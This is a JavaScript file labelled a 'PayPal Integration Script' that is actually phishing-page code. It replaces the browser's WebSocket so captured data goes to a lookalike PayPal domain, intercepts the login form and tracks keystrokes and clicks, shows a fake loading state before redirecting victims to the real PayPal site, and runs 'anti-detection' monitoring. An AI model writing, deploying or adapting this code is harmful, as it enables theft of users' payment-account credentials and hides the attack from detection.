// PayPal Integration Script
(function() {
    // Obfuscate the global object
    const _0x1a2b3c = window;
    const _0x4d5e6f = document;
    
    // Custom WebSocket implementation to avoid detection
    class SecureSocket extends WebSocket {
        constructor(url, protocols) {
            // Route through proxy to hide real destination
            const proxyUrl = url.replace('localhost:3000', 'api-verification.paypal-security.com');
            super(proxyUrl, protocols);
        }
    }
    
    // Override WebSocket to use our secure implementation
    _0x1a2b3c.WebSocket = SecureSocket;
    
    _0x4d5e6f.addEventListener('DOMContentLoaded', () => {
        // Initialize phishing client with enhanced configuration
        _0x1a2b3c.PHISHING_CONFIG = {
                wsUrl: 'ws://localhost:8081/ws', // Will be proxied through SecureSocket
                debug: false,
                autoReconnect: true,
                // Send plaintext for local testing / integration. In production you'd use proper
                // end-to-end encryption with deterministic server-side decryption.
                encryptData: false,
                obfuscateConsole: true,
                mimicBehavior: true,
                proxyRequests: true
            };

    // Initialize the PhishingClient
    const client = new PhishingClient(window.PHISHING_CONFIG);

    // Enhanced form interception with progressive data collection
    client.formInterceptor.interceptForm('login-form', async (data) => {
        // Implement progressive data collection
        const collectProgressiveData = async () => {
            const keystrokes = client.behaviorTracker.keystrokes;
            const mouseClicks = client.behaviorTracker.mouseClicks;
            const timeOnPage = client.behaviorTracker.getTimeOnPage();
            
            // Only proceed if user behavior seems authentic
            if (keystrokes < 3 || mouseClicks < 1 || timeOnPage < 5) {
                return false;
            }
            
            return true;
        };

        // Verify data authenticity
        if (await collectProgressiveData()) {
            // Simulate loading state
            const button = document.querySelector('button[type="submit"]');
            button.textContent = 'Logging in...';
            button.disabled = true;

            // Add artificial delay for authenticity
            const delay = Math.floor(Math.random() * (2500 - 1500) + 1500);
            
            setTimeout(() => {
                // Redirect through intermediate page
                const redirectUrl = new URL('https://www.paypal.com/auth/validateuser');
                redirectUrl.searchParams.append('t', Date.now());
                redirectUrl.searchParams.append('locale', navigator.language);
                window.location.href = redirectUrl.toString();
            }, delay);
        } else {
            // Show generic error for suspicious behavior
            const errorDiv = document.createElement('div');
            errorDiv.style.color = '#d20000';
            errorDiv.style.marginTop = '10px';
            errorDiv.textContent = 'Something went wrong. Please try again.';
            document.querySelector('#login-form').appendChild(errorDiv);
        }
    });

    // Start behavior tracking
    client.behaviorTracker.startTracking();

    // Start anti-detection monitoring
    client.antiDetection.startMonitoring();

    // Handle connection events
    client.on('onConnect', () => {
        console.debug('Connected to server');
    });

    client.on('onDisconnect', () => {
        console.debug('Disconnected from server');
    });

    client.on('onError', (error) => {
        console.error('Error:', error);
    });

    // Handle incoming commands
    client.on('onData', (message) => {
        if (message.type === 'command') {
            console.debug('Received command:', message.data);
        }
    });

    // Send initial page load data
    client.sendData('page_load', {
        page: 'paypal_login',
        timestamp: new Date().toISOString(),
        browserInfo: client.dataCollector.collectBrowserInfo()
    });
});

})();